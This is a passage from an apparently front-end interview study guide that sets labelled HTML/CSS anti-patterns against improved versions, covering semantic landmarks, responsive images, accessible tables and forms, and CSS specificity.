> Interviewers frequently ask: *"When should you use `<article>`, `<section>`, or `<div>`?"* Answer with the **RSS Syndication Test**: if you lifted the block out onto a blank page or feed reader and it still made complete standalone sense, it is an `<article>`; if it is a titled chapter of the current page, it is a `<section>`; if it exists solely for styling or Grid/Flex tracks, it is a `<div>`.

### Questions

1. Refactor "Div-Soup" Blog Layout into Navigable Landmarks & Sequential Headings

```text
Scenario: A documentation page is built entirely from <div class="top-bar">, <div class="nav">, <div class="content">, <div class="h1">, and jumps straight to <h4> for small uppercase eyebrows.
Goal: Restore a clean landmark rotor (banner, labeled navigations, main, article, complementary, contentinfo) and zero heading-level skips while keeping the small eyebrow visual style.
```

#### 1. Baseline: Div-Soup + Heading Skip for Font Size **0 Landmarks + Broken Outline**

Screen readers report zero landmarks and a broken `h1 → h4` jump because tags were chosen for visual font size.

```html
<!-- Anti-pattern: zero landmarks, fake div heading, and h4 chosen just because it looks small -->
<div class="top-bar">
    <div class="nav"><a href="/">Home</a> <a href="/docs">Docs</a></div>
</div>
<div class="page">
    <div class="main">
        <h4>ARCHITECTURE GUIDE</h4>
        <h1>Event-Driven Billing</h1>
        <h4>1. Idempotency Keys</h4>
        <p>Every webhook carries a unique event ID.</p>
    </div>
    <div class="sidebar">On this page...</div>
</div>
<!-- Accessibility rotor: 0 landmarks; heading jump h1 -> h4 flagged by axe-core -->
```

```css
.top-bar {
    padding: 12px 24px;
    border-bottom: 1px solid #28303a;
}
/* Visual look hides the fact that assistive tech sees zero page structure */
```

#### 2. Optimal: Semantic Landmarks + CSS Eyebrow Decoupled from Heading Rank **6 Clean Landmarks + Valid Outline**

Use real landmark elements, keep `<p class="eyebrow">` (or CSS `::before`) for the decorative kicker above `<h1>`, and step cleanly from `<h1>` to `<h2>`.

```html
<header class="site-header">
    <nav aria-label="Primary">
        <a href="/">Home</a>
        <a href="/docs">Docs</a>
    </nav>
</header>

<div class="layout-grid">
    <main id="main-content">
        <article aria-labelledby="doc-title">
            <p class="eyebrow">Architecture Guide</p>
            <h1 id="doc-title">Event-Driven Billing</h1>
            <p>Published <time datetime="2026-12-11">December 11, 2026</time></p>

            <h2>1. Idempotency Keys</h2>
            <p>Every webhook carries a unique event ID.</p>
        </article>
    </main>

    <aside aria-label="Table of contents">
        <nav aria-label="On this page">
            <a href="#doc-title">Overview</a>
        </nav>
    </aside>
</div>

<footer class="site-footer">&copy; 2026 Acme Docs</footer>
<!-- Accessibility rotor: banner, Primary navigation, main, article, complementary, On this page navigation, contentinfo -->
<!-- Heading outline: h1 -> h2 (0 rank skips) -->
```

```css
/* Small uppercase eyebrow styled via CSS class instead of abusing <h4> */
.eyebrow {
    margin: 0 0 8px;
    font-size: 0.75rem;
    font-weight: 700;
    letter-spacing: 0.08em;
    text-transform: uppercase;
    color: #2dd4bf;
}
/* Decouples visual hierarchy from semantic heading rank */
```

> **Interactive animation:** `q03-div-soup-refactor`

2. Button vs Link (`<button>` vs `<a href>`) Semantic Contract

```text
Scenario: Developers often write `<div onclick="save()">Save</div>` or `<a href="#" onclick="openModal()">Settings</a>`.
Identify what breaks for keyboard users, middle-click tabs, right-click "Copy Link", and screen readers, and write the exact rule + markup for navigation vs in-page action.
```

#### 1. Baseline: `<div onclick>` and `<a href="#">` **No Keyboard Focus + Broken URL Hash**

A bare `<div>` cannot be tabbed to or triggered with `Enter`/`Space`; `<a href="#">` scrolls to the top of the page, pollutes URL history, and breaks middle-click "Open in new tab".

```html
<!-- Anti-pattern 1: non-focusable div acting as a button -->
<div class="btn" onclick="saveProfile()">Save Profile</div>

<!-- Anti-pattern 2: anchor with dummy href="#" acting as a modal trigger -->
<a class="btn" href="#" onclick="openSettingsModal()">Open Settings</a>
<!-- Keyboard test: Tab skips "Save Profile" completely; middle-clicking "Open Settings" opens a broken blank/duplicate tab -->
```

```css
.btn {
    display: inline-block;
    padding: 8px 14px;
    cursor: pointer;
}
/* Cursor looks clickable to a mouse, but element has role="generic" and tabIndex=-1 */
```

#### 2. Optimal: `<a href>` Changes URLs; `<button type="button">` Triggers Actions **Full Keyboard + Native Role**

If activating the control navigates to a URL (page or `#section`), use `<a href="...">`. If it mutates state, submits data, or toggles UI (modals, menus, theme toggles), use `<button type="button">` (`type="button"` prevents accidental form submission when placed inside a `<form>`).

```html
<!-- Navigation to a real URL -> <a href="..."> (supports middle-click, copy link, Enter key) -->
<a class="btn-link" href="/account/billing">Billing History</a>

<!-- In-page state action -> <button type="button"> (supports Tab, Enter, Space, disabled state) -->
<button class="btn-action" type="button" aria-haspopup="dialog">Open Settings</button>
<!-- Accessibility tree: role="link" for Billing History; role="button" for Open Settings -->
```

```css
.btn-link,
.btn-action {
    display: inline-flex;
    align-items: center;
    padding: 8px 14px;
    font: inherit;
    border-radius: 6px;
    text-decoration: none;
    cursor: pointer;
}
/* Both share identical visual styling while preserving native browser & keyboard semantics */
```

---

<a id="4-links-lists-tables-and-media"></a>

## 4. Links, Lists, Data Tables & Responsive Media

### Theory

- **CLS Prevention on `<img>`** `width + height` <!-- great -->
- **Below-the-Fold Media** `loading="lazy"` <!-- good -->
- **Hero LCP Image** `fetchpriority="high"` <!-- great -->
- **Lazy-Loading LCP Hero** `Delays LCP!` <!-- bad -->

Rich documents weave together hypertext links, structured lists, genuine two-dimensional data tables, and responsive images/video. Each carries built-in performance, security, and accessibility contracts in modern HTML.

1. **Links (`<a>`):** External links opening a new tab (`target="_blank"`) automatically receive implicit `rel="noopener"` in modern browsers so the opened tab cannot hijack `window.opener`; add `rel="noopener noreferrer"` when you also want to strip the `Referer` HTTP header, and warn users when a link opens a new window. Use `download="report.csv"` for same-origin file downloads.
2. **Three List Types (`<ul>`, `<ol>`, `<dl>`):** Use `<ul>` when item order does not change meaning, `<ol>` (with `start` or `reversed` attributes) for steps/rankings, and `<dl>` (`<dt>` term + `<dd>` definition) for key-value metadata pairs or glossaries. Screen readers announce list length (*"list, 5 items"*) automatically.
3. **Accessible Data Tables (`<table>`):** Reserve HTML `<table>` strictly for **genuine 2D matrix data** (financial ledgers, feature matrices, schedules — never page layout). Always include `<caption>` to title the table, `<thead>`/`<tbody>`/`<tfoot>` for row groups, and `<th scope="col">` / `<th scope="row">` so screen readers announce the column and row header as a user moves cell-to-cell.
4. **Responsive Images (`srcset` + `sizes` vs `<picture>`):**
   - **Resolution / Width Switching (`<img srcset="... 400w, ... 800w" sizes="...">`):** Same crop at multiple pixel widths. `sizes` tells the browser how wide the image slot will be in CSS pixels *before* CSS even finishes downloading, and the browser multiplies that slot width by `devicePixelRatio` to pick the smallest sharp file.
   - **Art Direction & Next-Gen Format Fallback (`<picture>`):** Multiple `<source>` tags let you swap crops across breakpoints (`media="(min-width: 768px)"`) or serve AVIF → WebP → JPEG fallback deterministically.
5. **Preventing Cumulative Layout Shift (CLS) & Optimizing LCP:** Always set intrinsic `width` and `height` attributes on `<img>` and `<video>` so the browser computes the exact aspect ratio immediately and reserves layout space before bytes arrive. Add `loading="lazy"` and `decoding="async"` to **off-screen** images, while keeping your above-the-fold hero image **eager** with `fetchpriority="high"`.

```text
Example 1: How Browser Selects From `srcset` Using `sizes` and `devicePixelRatio` (DPR)

Markup:
  srcset="hero-400.avif 400w, hero-800.avif 800w, hero-1600.avif 1600w"
  sizes="(min-width: 960px) 720px, 100vw"

Case A — Mobile phone: viewport = 360px CSS, DPR = 2x
  1. Match `sizes`: 360px < 960px -> slot width = 100vw = 360 CSS px
  2. Multiply by DPR: 360 * 2 = 720 physical pixels needed
  3. Pick smallest candidate >= 720w -> downloads `hero-800.avif` (saves 75% bytes vs 1600w!)

Case B — Retina laptop: viewport = 1440px CSS, DPR = 2x
  1. Match `sizes`: 1440px >= 960px -> slot width = 720 CSS px
  2. Multiply by DPR: 720 * 2 = 1440 physical pixels needed
  3. Pick smallest candidate >= 1440w -> downloads `hero-1600.avif`
```

> **Analogy** 🖼️
>
> **Picture it — pre-framed gallery walls**
>
> Omitting `width` and `height` on `<img>` is hanging paintings without measuring frames first: every time a delivery truck arrives with a new canvas, workers shove all the plaques and paragraphs down the wall while visitors are mid-sentence (Layout Shift!). Providing `width="1600" height="900"` hangs an exact 16:9 empty frame on millisecond zero so nothing jumps when the painting slides in.

> **Interactive animation:** `t04-responsive-media`

```javascript
// Deterministic browser `srcset` candidate picker for a given CSS slot width and DPR
function pickSrcset(candidates, slotCssPx, dpr) {
    const neededPhysicalPx = slotCssPx * dpr;
    const sorted = [...candidates].sort((a, b) => a.w - b.w);
    return sorted.find((c) => c.w >= neededPhysicalPx) || sorted[sorted.length - 1];
}

const candidates = [
    { src: "hero-400.avif", w: 400 },
    { src: "hero-800.avif", w: 800 },
    { src: "hero-1600.avif", w: 1600 },
];

console.log(JSON.stringify(pickSrcset(candidates, 360, 2))); // {"src":"hero-800.avif","w":800}
console.log(JSON.stringify(pickSrcset(candidates, 720, 2))); // {"src":"hero-1600.avif","w":1600}
```

- **Strength — Intrinsic aspect-ratio reservation (`width` + `height` + CSS `height: auto`).** Modern user-agent stylesheets apply `aspect-ratio: attr(width) / attr(height)` automatically, driving image-caused CLS to `0.00`.
- **Weakness — `<iframe>` embeds carry third-party CPU, memory, and security risk.** Unsandboxed third-party iframes load full sub-documents; always lock privileges down with `sandbox="allow-scripts allow-same-origin"` and `loading="lazy"`.

> **Warning**
>
> Never put `loading="lazy"` on your above-the-fold hero banner! Lazy images wait until Layout proves they intersect the viewport before even queueing a network request, adding 200–600 ms of idle delay straight onto your **Largest Contentful Paint (LCP)**.

### Questions

1. Zero-CLS Responsive Hero Image with AVIF/WebP Fallback and Fast LCP

```text
Scenario: A marketing landing page serves a single 2.4 MB `hero.png` with no dimensions and `loading="lazy"`.
Metrics today: LCP = 4.1s, CLS = 0.28 on mobile.
Design the optimal <picture> + CSS rules for an above-the-fold hero banner (max 720px on >=960px screens, full width on mobile) vs below-the-fold gallery thumbnails.
```

#### 1. Baseline: Unsized Single PNG with Lazy-Loaded Hero **High CLS + Slow 4.1s LCP**

Missing `width`/`height` triggers a massive downward layout jump on decode, `loading="lazy"` stalls the hero fetch until after first layout, and mobile phones waste megabytes downloading a desktop PNG.

```html
<!-- Anti-pattern: lazy-loading the LCP hero + missing intrinsic width/height + single giant PNG -->
<section class="hero">
    <img src="/images/hero-uncompressed.png" loading="lazy" alt="Cluster topology overview" />
</section>
<!-- Result: CLS = 0.28 when image decodes; LCP delayed while browser waits on layout intersection -->
```

```css
.hero img {
    width: 100%;
}
/* Without HTML width/height attributes, initial height = 0px -> jumps to ~202px on mobile load! */
```

#### 2. Optimal: Eager High-Priority `<picture>` with Intrinsic Dimensions **0.00 CLS + Optimal Bytes**

Provide AVIF and WebP `<source>` sets with `sizes`, keep the hero eager with `fetchpriority="high"`, and supply explicit `width` and `height` paired with CSS `height: auto`.

```html
<section class="hero">
    <picture>
        <source
            type="image/avif"
            srcset="/images/hero-400.avif 400w, /images/hero-800.avif 800w, /images/hero-1600.avif 1600w"
            sizes="(min-width: 960px) 720px, 100vw" />
        <source
            type="image/webp"
            srcset="/images/hero-400.webp 400w, /images/hero-800.webp 800w, /images/hero-1600.webp 1600w"
            sizes="(min-width: 960px) 720px, 100vw" />
        <img
            src="/images/hero-800.jpg"
            width="1600"
            height="900"
            fetchpriority="high"
            decoding="async"
            alt="Cluster topology showing three active availability zones" />
    </picture>
</section>
<!-- Below-the-fold gallery thumbnails use loading="lazy" instead of fetchpriority="high" -->
<!-- Result: Browser reserves exact 16:9 box on frame 1 (CLS = 0.00) and downloads ~48KB AVIF on mobile -->
```

```css
.hero img {
    display: block;
    max-inline-size: 100%;
    block-size: auto;
}
/* Browser maps width="1600" height="900" -> aspect-ratio: 1600 / 900 automatically */
```

> **Interactive animation:** `q04-cls-hero-fix`

2. Accessible Financial Data Table with Responsive Horizontal Scroll Container

```text
Scenario: Render a quarterly latency SLA matrix (Service vs P50, P95, P99, Error Rate) that:
  1. Announces column and row headers accurately in VoiceOver/NVDA.
  2. Never blows out a 360px mobile screen horizontally, scrolling smoothly inside a keyboard-focusable container.
```

#### 1. Baseline: Headerless `<td>` Table Overflowing Viewport **Unlabeled Cells + Page Overflow**

Using `<td>` for headers strips column/row associations in screen readers, and an unwrapped wide table forces a broken horizontal scrollbar on the entire `<body>`.

```html
<!-- Anti-pattern: no caption, no <th scope>, overflows 360px mobile viewport -->
<table>
    <tr><td>Service</td><td>P50</td><td>P99</td><td>Error Rate</td></tr>
    <tr><td>Auth API</td><td>14 ms</td><td>62 ms</td><td>0.01%</td></tr>
</table>
<!-- Screen reader reads "62 ms" with zero indication that it belongs to "Auth API" + "P99" -->
```

```css
table {
    width: 640px;
}
/* On a 360px phone, forces 280px horizontal overflow across the entire page! */
```

#### 2. Optimal: Semantic `<caption>` + `<th scope>` Inside Focusable Overflow Wrapper **WCAG Table + Safe Mobile Scroll**

Use `<caption>`, `<thead>`/`<tbody>`, `<th scope="col">` and `<th scope="row">`, wrapped in an `overflow-x: auto` region with `tabindex="0"` and `role="region"` so keyboard users can scroll horizontally with arrow keys.

```html
<div class="table-scroll" role="region" aria-labelledby="sla-caption" tabindex="0">
    <table class="data-table">
        <caption id="sla-caption">Q4 Production Service Latency &amp; Error SLAs</caption>
        <thead>
            <tr>
                <th scope="col">Service</th>
                <th scope="col">P50</th>
                <th scope="col">P99</th>
                <th scope="col">Error Rate</th>
            </tr>
        </thead>
        <tbody>
            <tr>
                <th scope="row">Auth API</th>
                <td>14 ms</td>
                <td>62 ms</td>
                <td>0.01%</td>
            </tr>
            <tr>
                <th scope="row">Ledger Worker</th>
                <td>21 ms</td>
                <td>88 ms</td>
                <td>0.00%</td>
            </tr>
        </tbody>
    </table>
</div>
<!-- Screen reader announces cell (1,3): "P99, Auth API, 62 ms" -->
```

```css
.table-scroll {
    max-inline-size: 100%;
    overflow-x: auto;
    border: 1px solid #28303a;
    border-radius: 8px;
}

.data-table {
    inline-size: 100%;
    min-inline-size: 32rem;
    border-collapse: collapse;
    font-variant-numeric: tabular-nums;
}

.data-table th,
.data-table td {
    padding: 10px 14px;
    text-align: start;
    border-bottom: 1px solid #1e252d;
}
/* tabular-nums aligns digits vertically; page viewport stays locked at 100% width */
```

---

<a id="5-forms-inputs-and-native-validation"></a>

## 5. Forms, Accessible Controls & Native Validation

### Theory

- **Label Association** `<label for="id">` <!-- great -->
- **Touch Target Minimum** `44 × 44 CSS px` <!-- good -->
- **`disabled` Submitted?** `No (omitted)` <!-- ok -->
- **Placeholder as Label** `Fails WCAG 3.3.2` <!-- bad -->

Forms are how users send structured state back to your application. Every native HTML control (`<input>`, `<select>`, `<textarea>`, `<button>`) ships with built-in keyboard handling, mobile virtual-keyboard switching, password-manager autofill hooks, and client-side constraint validation — **provided** you wire `id`, `name`, `<label>`, and `<fieldset>` properly.

1. **`id` vs `name` Have Completely Different Jobs:** `id` connects `<label for="email">` and `aria-describedby` in the DOM; `name` is the payload key serialized into `FormData` or the HTTP request (`email=ada%40example.com`). An input **without a `name` attribute is never submitted**!
2. **Every Control Must Have a Persistent `<label>`:** Clicking a `<label>` focuses or toggles its linked input (expanding the hit target for checkboxes and radios). Never replace `<label>` with `placeholder`: placeholders vanish the instant the user types, straining short-term memory and failing contrast guidelines.
3. **Group Related Radios & Checkboxes with `<fieldset>` + `<legend>`:** When a user tabs into a radio button `"Monthly"`, `<fieldset>` + `<legend>Billing Cycle</legend>` makes screen readers announce *"Billing Cycle, group — Monthly, radio button, 1 of 2"*.
4. **`disabled` vs `readonly`:** A `disabled` input cannot be focused, skips validation, and is **excluded** from form submission. A `readonly` text input **can** be focused and copied, skips constraint validation edits, and **is included** in form submission.
5. **Semantic Input Types Unlock Mobile Keyboards & Built-In Validation:** `type="email"`, `type="url"`, `type="tel"`, `type="number"` (`min`, `max`, `step`), `type="date"`, and `pattern="..."` + `required` validate natively before `submit` fires, while `inputmode="numeric"` summons a digit keypad for credit cards or OTP codes (`type="text" inputmode="numeric"`) without adding unwanted number-spinner arrows.

```text
Example 1: Form Control Serialization & State Rules

Control Markup                                      Focusable?   Submitted in FormData?
----------------------------------------------------------------------------------------
1. <input name="email" value="ada@example.com">     Yes          Yes ("email=ada@example.com")
2. <input id="email" value="ada@example.com">       Yes          NO  (missing `name` attribute!)
3. <input name="plan" value="pro" disabled>         No           NO  (`disabled` controls omitted)
4. <input name="org" value="Acme" readonly>         Yes          Yes ("org=Acme")
5. <input type="checkbox" name="tos" checked>       Yes          Yes ("tos=on" or `value`)
```

> **Analogy** 📋
>
> **Picture it — customs declaration card**
>
> `<label>` is the printed question above the box (*"Passport Number"*); `placeholder` is a faint pencil example printed *inside* the box that gets erased as soon as your pen touches the paper; `name` is the barcode column ID the scanner reads at the gate. If there is no barcode (`name`), the scanner skips your answer completely.

> **Interactive animation:** `t05-form-lifecycle`

```javascript
// Exact HTML FormData serialization invariant: must have `name`, not `disabled`, and if checkable, `checked`
function serializeControls(controls) {
    return controls
        .filter((c) => c.name && !c.disabled && (!c.checkable || c.checked))
        .map((c) => `${c.name}=${c.value}`);
}

const fields = [
    { name: "email", value: "ada@example.com" },
    { name: "", value: "ignored-no-name" },
    { name: "plan", value: "pro", disabled: true },
    { name: "tos", value: "yes", checkable: true, checked: true },
    { name: "promo", value: "yes", checkable: true, checked: false },
];
console.log(JSON.stringify(serializeControls(fields))); // ["email=ada@example.com","tos=yes"]
```

- **Strength — Zero-JS progressive resilience.** Native `<form method="post" action="/signup">` with `required`, `type="email"`, and `minlength="12"` works even before JavaScript hydrates.
- **Weakness — `type="number"` mangles non-arithmetic digit strings.** Never use `type="number"` for ZIP codes (`02138` loses its leading zero!), credit cards, or 6-digit OTPs — use `type="text" inputmode="numeric" pattern="[0-9]*"` instead.

> **Warning**
>
> Setting `font-size` below `16px` (`1rem`) on `<input>` or `<textarea>` causes iOS Safari to **auto-zoom the entire viewport** whenever the user taps the field, breaking your layout until they manually pinch back out. Always keep form control text at `>= 1rem`.

### Questions

1. Accessible Payment & OTP Form Without `type="number"` Pitfalls or Missing Labels

```text
Scenario: Build a 6-digit verification code and billing cycle form that:
  1. Preserves leading zeros (e.g. "004819") while opening the numeric keypad on iOS/Android and enabling SMS autofill.
  2. Groups "Monthly" vs "Annual" radio options accessibly for screen readers.
  3. Avoids iOS Safari auto-zoom on tap and links inline hint text via `aria-describedby`.
```

#### 1. Baseline: Placeholder-Only `type="number"` Form **Strips Leading Zeros + Fails a11y**

`type="number"` treats `"004819"` as integer `4819`, `13px` font triggers forced iOS viewport zoom, placeholder disappears while typing, and ungrouped radios lack context.

```html
<!-- Anti-pattern: placeholder-only, type="number" for OTP, ungrouped radios without shared legend -->
<form>
    <input type="number" placeholder="6-digit code" />
    <div>
        <input type="radio" name="cycle" value="monthly" /> Monthly
        <input type="radio" name="cycle" value="annual" /> Annual
    </div>
    <button>Verify</button>
</form>
<!-- Bug 1: OTP input lacks `name` -> FormData is missing the OTP! -->
<!-- Bug 2: Typing 004819 with spinner arrow mutates value numerically; 13px font zooms iOS -->
```

```css
input {
    font-size: 13px;
}
/* Triggers forced iOS Safari viewport zoom on tap because 13px < 16px */
```

#### 2. Optimal: `<label>` + `inputmode="numeric"` + `autocomplete="one-time-code"` + `<fieldset>` **Leading Zeros Safe + WCAG AA**

Pair `<label for>` + `aria-describedby` with `type="text" inputmode="numeric" pattern="[0-9]{6}" autocomplete="one-time-code"`, wrap radios in `<fieldset>`/`<legend>`, and keep `font-size: 1rem`.

```html
<form action="/verify" method="post">
    <div class="field">
        <label for="otp-code">6-digit verification code</label>
        <input
            id="otp-code"
            name="otp"
            type="text"
            inputmode="numeric"
            autocomplete="one-time-code"
            pattern="[0-9]{6}"
            maxlength="6"
            aria-describedby="otp-hint"
            required />
        <p id="otp-hint" class="field-hint">Enter the 6 digits sent to your phone (leading zeros count).</p>
    </div>

    <fieldset class="radio-group">
        <legend>Billing cycle</legend>
        <label class="radio-option">
            <input type="radio" name="cycle" value="monthly" checked />
            <span>Monthly ($19/mo)</span>
        </label>
        <label class="radio-option">
            <input type="radio" name="cycle" value="annual" />
            <span>Annual ($15/mo, save 21%)</span>
        </label>
    </fieldset>

    <button type="submit">Verify &amp; Continue</button>
</form>
<!-- FormData on submit: otp=004819&cycle=monthly (leading zeros preserved, SMS autofill enabled) -->
```

```css
.field input {
    display: block;
    inline-size: 100%;
    min-block-size: 44px;
    padding: 10px 12px;
    font-size: 1rem; /* >= 16px prevents iOS Safari auto-zoom */
    letter-spacing: 0.15em;
}

.radio-option {
    display: flex;
    align-items: center;
    gap: 10px;
    min-block-size: 44px; /* WCAG 2.5.5 comfortable touch target */
    cursor: pointer;
}
/* Clicking anywhere on the label text toggles the radio button natively */
```

> **Interactive animation:** `q05-otp-form`

2. Instant Validation UX Without Premature Red Errors on Untouched Empty Fields

```text
Scenario: Styling `input:invalid { border-color: red; }` makes every `required` input glow angry red the millisecond the page loads, before the user has even clicked a field!
Fix the CSS selector so error styling appears only AFTER the user has interacted with the field.
```

#### 1. Baseline: Raw `:invalid` Selector **Premature Red Wall on Page Load**

`:invalid` evaluates true immediately on every empty `required` field during initial render.

```html
<div class="field">
    <label for="work-email">Work Email</label>
    <input id="work-email" name="email" type="email" required />
</div>
<!-- Initial load state: input is empty + required -> matches :invalid immediately! -->
```

```css
/* Anti-pattern: shouts red errors at the user before they type a single character */
input:invalid {
    border: 2px solid #f48771;
}
/* User experience defect: form looks broken on millisecond zero */
```

#### 2. Optimal: Native `:user-invalid` Pseudo-Class **Errors Only After User Interaction**

Modern CSS `:user-invalid` (and `:user-valid`) matches an invalid control **only after** the user has edited it and blurred, or attempted to submit the form!

```html
<div class="field">
    <label for="work-email-clean">Work Email</label>
    <input id="work-email-clean" name="email" type="email" required />
    <span class="error-msg" aria-live="polite">Enter a valid company email address.</span>
</div>
<!-- Initial load: calm neutral border; turns red + reveals hint only after dirty blur or submit -->
```

```css
.field .error-msg {
    display: none;
    color: #f48771;
    font-size: 0.875rem;
}

.field input:user-invalid {
    border-color: #f48771;
    outline-color: #f48771;
}

.field input:user-invalid + .error-msg {
    display: block;
}
/* Zero JavaScript required for dirty-touched validation state! */
```

---

<a id="unit-2"></a>

## Unit 2 — CSS Cascade, Box Model & Visual Foundations

How the browser resolves competing CSS declarations, calculates every pixel of an element's box, scales fluid units across screens, and renders color and typography.

---

<a id="6-selectors-cascade-specificity-and-inheritance"></a>

## 6. Selectors, Cascade, Specificity & Inheritance

### Theory

- **Inline Style (`style="..."`)** `Beats (A, B, C)` <!-- bad -->
- **ID Selector (`#nav`)** `(1, 0, 0)` <!-- ok -->
- **Class / Attr / Pseudo-Class** `(0, 1, 0)` <!-- great -->
- **Element / Pseudo-Element** `(0, 0, 1)` <!-- good -->

When five different CSS rules target the same `<button>` and set `color`, the **Cascade** is the exact tie-breaking algorithm that picks one winner for every `(element, property)` pair. Once the cascade finishes (or finds zero matching rules), **Inheritance** fills in unset typographic properties from the parent element, while non-inherited box properties fall back to their spec `initial` value.

1. **Step 1 — Origin & Importance Precedence (Highest to Lowest):**
   - Transitioning values currently mid-flight
   - User-Agent `!important` → User `!important` → **Author `!important`** (note: `!important` *inverts* normal origin order so user accessibility overrides beat author `!important`!)
   - Active `@keyframes` animations
   - Normal **Author styles** (your stylesheets) → User styles → User-Agent defaults (browser defaults)
2. **Step 2 — Cascade Layers (`@layer`) & Inline Styles:** Inside normal author styles, an inline `style="..."` attribute beats any selector, and later/unlayered `@layer` blocks beat earlier layers *before* specificity is even checked (covered in depth in Topic 23).
3. **Step 3 — Specificity Tuple `(A, B, C)` (Lexicographic, NOT Base-10!):**
   - `A` = count of **ID selectors** (`#header`)
   - `B` = count of **class selectors** (`.btn`), **attribute selectors** (`[type="submit"]`), and **pseudo-classes** (`:hover`, `:focus-visible`, `:nth-child()`)
   - `C` = count of **type (tag) selectors** (`button`, `nav`) and **pseudo-elements** (`::before`, `::after`)
   - Combinators (` `, `>`, `+`, `~`) and the universal selector (`*`) add `(0, 0, 0)`. `:where(...)` always has `(0, 0, 0)`; `:is(...)`, `:not(...)`, and `:has(...)` adopt the specificity of their **most specific argument**.
   - **Crucial invariant:** `(1, 0, 0)` beats `(0, 99, 99)` because tuples compare left-to-right column by column, never as a 3-digit base-10 number!
4. **Step 4 — Source Order:** If `(A, B, C)` is an exact tie, the rule declared **last** in stylesheet order wins.
5. **Inheritance & Reset Keywords:** Text and list properties (`color`, `font-*`, `line-height`, `text-align`, `visibility`, `cursor`, `--custom-props`) **inherit** automatically from parent to child; box properties (`margin`, `padding`, `border`, `width`, `background`) **do not** (though `<button>` and `<input>` set User-Agent `font` rules, so they need `font: inherit`).
   - `inherit`: force parent's computed value.
   - `initial`: reset to CSS spec default (careful: `display: initial` is `inline`, even on a `<div>`!).
   - `revert`: roll back author styles to the browser's User-Agent stylesheet (restoring `<div>` to `display: block`).
   - `unset`: acts as `inherit` for inherited properties and `initial` for non-inherited properties.

```text
Example 1: Computing Specificity Tuples (A, B, C)

Selector                                  IDs (A)   Classes/Attrs/Pseudo-C (B)   Tags/Pseudo-E (C)   Tuple
--------------------------------------------------------------------------------------------------------------
1. *                                      0         0                            0                   (0, 0, 0)
2. :where(#app .card.is-featured)         0         0                            0                   (0, 0, 0)
3. ul > li::marker                        0         0                            3                   (0, 0, 3)
4. .btn:hover                             0         2                            0                   (0, 2, 0)
5. nav#top .link[aria-current="page"]     1         2                            1                   (1, 2, 1)
```

> **Analogy** 🏅
>
> **Picture it — Olympic medal table**
>
> Specificity `(A, B, C)` works like an Olympic medal ranking (**Gold, Silver, Bronze**): one ID (`1 Gold`) beats twelve classes (`12 Silvers`) every single time, no matter how many classes you chain together. Only when two selectors tie on Golds do Silvers break the tie, and only when all three columns tie does the later rule on the page win.

> **Interactive animation:** `t06-cascade-specificity`

```javascript
// Lexicographic specificity comparator: compares [A, B, C] column by column
function compareSpecificity(tupleA, tupleB) {
    for (let i = 0; i < 3; i++) {
        if (tupleA[i] !== tupleB[i]) {
            return tupleA[i] > tupleB[i] ? "first wins" : "second wins";
        }
    }
    return "tie -> later source order wins";
}

// 1 ID (1,0,0) vs 12 chained classes (0,12,0)
console.log(compareSpecificity([1, 0, 0], [0, 12, 0])); // first wins
// .card.active (0,2,0) vs [data-open] p (0,1,1)
console.log(compareSpecificity([0, 2, 0], [0, 1, 1]));  // first wins
// Exact tie falls through to stylesheet source order
console.log(compareSpecificity([0, 1, 1], [0, 1, 1]));  // tie -> later source order wins
```

- **Strength — Flat `(0, 1, 0)` single-class selectors stay effortless to override.** Keeping base components at `(0, 1, 0)` (or `(0, 0, 0)` via `:where()`) means modifier classes `.btn-danger` win cleanly without `!important`.
- **Weakness — Styling via `#id` selectors triggers `!important` escalation wars.** Once `#sidebar .btn` has `(1, 1, 0)`, no utility class `.is-disabled` `(0, 1, 0)` can ever override it without inflating specificity or reaching for `!important`.

> **Warning**
>
> Ordering link pseudo-classes as `:hover` *after* `:active` breaks active-click feedback because a clicked mouse pointer is **simultaneously hovering and active**, and both selectors tie at `(0, 1, 0)`! Follow **LVFHA** order: `:link` → `:visited` → `:focus-visible` → `:hover` → `:active`.

### Questions

1. Fix a Specificity Escalation Bug Without `!important`

```text
Scenario: A legacy stylesheet wrote `#header nav ul li a.nav-link { color: #94a3b8; }` — specificity (1, 1, 4).
When you add `.is-active { color: #2dd4bf; }` — specificity (0, 1, 0) — to the active link, it stays grey!
Refactor the base and modifier selectors so `.is-active` wins cleanly with zero IDs and zero `!important`.
```

#### 1. Baseline: ID-Heavy Descendant Chain + `!important` Band-Aid **Specificity Debt (1, 1, 4)**

Slapping `!important` onto `.is-active` fixes today's bug by breaking future theme, focus, or disabled overrides.

```html
<header id="header">
    <nav aria-label="Main">
        <ul>
            <li><a class="nav-link is-active" href="/docs" aria-current="page">Docs</a></li>
        </ul>
    </nav>
</header>
<!-- Both rules match <a>; (1, 1, 4) crushes (0, 1, 0) unless !important is abused -->
```

```css
/* Legacy rule: specificity = (1, 1, 4) */
#header nav ul li a.nav-link {
    color: #94a3b8;
}

/* Fragile band-aid: escalates to Author !important origin */
.is-active {
    color: #2dd4bf !important;
}
/* Consequence: now even inline styles or disabled states cannot override .is-active without !important */
```

#### 2. Optimal: Flat Class Architecture (or `:where()` Base Defaults) **Clean (0, 1, 0) → (0, 2, 0)**

Reserve `id="header"` strictly for HTML anchors/JS/ARIA, style the base link with `.nav-link` `(0, 1, 0)` (or `:where(.nav-link)` `(0, 0, 0)`), and target the active state via `[aria-current="page"]` or `.nav-link.is-active` `(0, 2, 0)`.

```html
<header id="header">
    <nav aria-label="Main">
        <ul class="nav-list">
            <li><a class="nav-link" href="/docs" aria-current="page">Docs</a></li>
        </ul>
    </nav>
</header>
<!-- Bonus: styling [aria-current="page"] enforces accessibility and visual active state from one source of truth! -->
```

```css
/* Base link: specificity = (0, 1, 0) */
.nav-link {
    color: #94a3b8;
    text-decoration: none;
}

/* Active state tied directly to semantic ARIA attribute: specificity = (0, 2, 0) */
.nav-link[aria-current="page"],
.nav-link.is-active {
    color: #2dd4bf;
    font-weight: 600;
}
/* Computed color on active link: #2dd4bf (0 IDs, 0 !important) */
```

> **Interactive animation:** `q06-specificity-fix`

2. Why `<button>` Ignores `body { font-family: ... }` and How `inherit` vs `revert` Differ

```text
Scenario: You declare `body { font-family: "Inter", sans-serif; color: #e2e8f0; }`.
Every `<p>` and `<h2>` renders in Inter `#e2e8f0`, yet `<button>` renders in 13.3px system Arial with black text!
Explain the cascade mechanism causing this and write the minimal CSS reset that fixes form controls without breaking native checkboxes or focus outlines.
```

#### 1. Baseline: Destructive `all: unset` Reset **Destroys Native Borders & Focus Ring**

`all: unset` wipes out User-Agent `display`, padding, borders, and critical `:focus-visible` keyboard outlines!

```html
<p>Body paragraph in Inter</p>
